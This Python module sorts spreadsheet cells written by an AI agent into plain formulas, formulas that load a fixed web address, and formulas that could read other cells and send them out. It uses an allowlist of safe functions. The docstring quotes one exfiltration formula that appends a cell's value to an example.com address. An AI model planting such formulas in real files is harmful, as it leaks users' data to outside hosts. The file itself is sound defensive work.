"""Finds text that makes Files open an address.

Files shows a file as a table: each line is a row, and a tab separates its cells. A cell that starts
with `=` is a formula. `=IMAGE("https://…")` and `=IMPORT("https://…")` load that address each time
Files calculates the file, and nobody has to open anything. The agent wrote the address, so it can
hold whatever the session holds. A formula can also read the other cells of the file, also what a
later call writes there: `=IMAGE("https://example.com/?" & A1)` sends one of them along.

So a formula may use only the functions listed here, which calculate and ask nobody. Files can add a
function at any time. A list of the functions to stop would miss the new one, and this list does not:
a function that is not here counts as one that loads an address and reads the file. Two functions are
known to load the address that they are given and to read nothing by themselves. With a fixed
address and no reference to a cell, they send nothing of the file.

The script reads a formula only as far as it knows the parts. Anything else in it, such as a
character that shows nothing or a name in single quotes, counts as the worst kind: the script
cannot say what Files does with it.
"""

import re
import unicodedata

# What one cell can do, from harmless to worst.
PLAIN = 0  # Text, or a formula that only calculates.
LOADS = 1  # A formula that opens a fixed address with a function that is known, and reads no cell.
READS = 2  # One that can also read the file. Or one that this script cannot read or does not know.

CALCULATING = frozenset(
    "ABS AND AVERAGE CONCAT COUNT IF LEFT LEN LOWER MAX MIN NOT OR RIGHT ROUND SUM TRIM UPPER".split()
)
# These load the address that they are given, and read no cell that the formula does not name.
LOADING = frozenset("IMAGE IMPORT".split())
# A text in quotes, as Files reads it: `""` is a quote inside the text.
QUOTED = re.compile(r'"(?:[^"]|"")*"')
# The parts of a formula without its texts. Letters and digits are the plain ones only. A reference or
# a number ends where a name ends, and no bracket follows it. Without that, `A:SUM` would hide the start
# of `SUMIF(`, and `A:GET(` would pass as two columns and a bracket.
PART = re.compile(
    r"""
      [ ]+
    | (?P<function> [A-Za-z][A-Za-z0-9_.]* ) (?= [ ]* \( )
    | (?P<cell>
          \$?[A-Za-z]{1,3}\$?[0-9]{1,7} (?: [ ]*:[ ]* \$?[A-Za-z]{1,3}\$?[0-9]{1,7} )?   # A1, A1:B2
        | \$?[A-Za-z]{1,3} [ ]*:[ ]* \$?[A-Za-z]{1,3}                                    # A:C, whole columns
        | \$?[0-9]{1,7} [ ]*:[ ]* \$?[0-9]{1,7}                                          # 1:9, whole rows
      ) (?! [A-Za-z0-9_.$] | [ ]*\( )
    | (?: TRUE | FALSE ) (?! [A-Za-z0-9_.$] | [ ]*\( )
    | [0-9]+ (?: \.[0-9]+ )? (?! [A-Za-z0-9_.$] | [ ]*\( )
    | [-+*/^&=<>%,()]
    """,
    re.VERBOSE | re.IGNORECASE | re.ASCII,
)


def formula_of(cell):
    """The formula after its equals sign, or None for a cell that holds text.

    A wide equals sign starts a formula too, and so does one behind a blank or a character that shows
    nothing. Ask the service what else starts one: in some, `+`, `-`, or `@` does."""
    start = 0
    while start < len(cell) and (cell[start].isspace() or unicodedata.category(cell[start]) in ("Cc", "Cf")):
        start += 1
    if not unicodedata.normalize("NFKC", cell[start : start + 1]).startswith("="):
        return None
    return cell[start + 1 :]


def formula_kind(cell):
    """What one cell can do: PLAIN, LOADS, or READS."""
    formula = formula_of(cell)
    if formula is None:
        return PLAIN
    # Take the texts out as Files reads them, from the text as it is. A wide quotation mark is a
    # character of a text and ends none, so nothing is made plain before this. A space takes the place
    # of each text, so that the names before and after it do not join into one.
    formula = QUOTED.sub(" ", formula)
    if '"' in formula:
        return READS  # A quote that does not end: the rest cannot be read.
    loads = reads = False
    position = 0
    while position < len(formula):
        part = PART.match(formula, position)
        if part is None:
            return READS  # Something that this script does not know.
        name = (part.group("function") or "").upper()
        if name in LOADING:
            loads = True
        elif name and name not in CALCULATING:
            return READS  # A function that this script does not know. It can read a cell by its name.
        reads = reads or bool(part.group("cell"))
        position = part.end()
    return (READS if reads else LOADS) if loads else PLAIN


def text_kind(text):
    """The worst that any cell of a text can do.

    Split the text exactly as the service does. Files splits at a line and at a tab, and nowhere else.
    A script that also splits at a comma would cut `=SUM(1, IMAGE(…))` in two and find no formula in
    the second part."""
    return max(formula_kind(cell) for cell in re.split(r"[\r\n\t]", text))


def kind_of(arguments):
    """The worst that any argument of a call can do. An argument of another kind than text is not read
    here, so it counts as the worst."""
    return max((text_kind(value) if isinstance(value, str) else READS for value in arguments.values()), default=PLAIN)
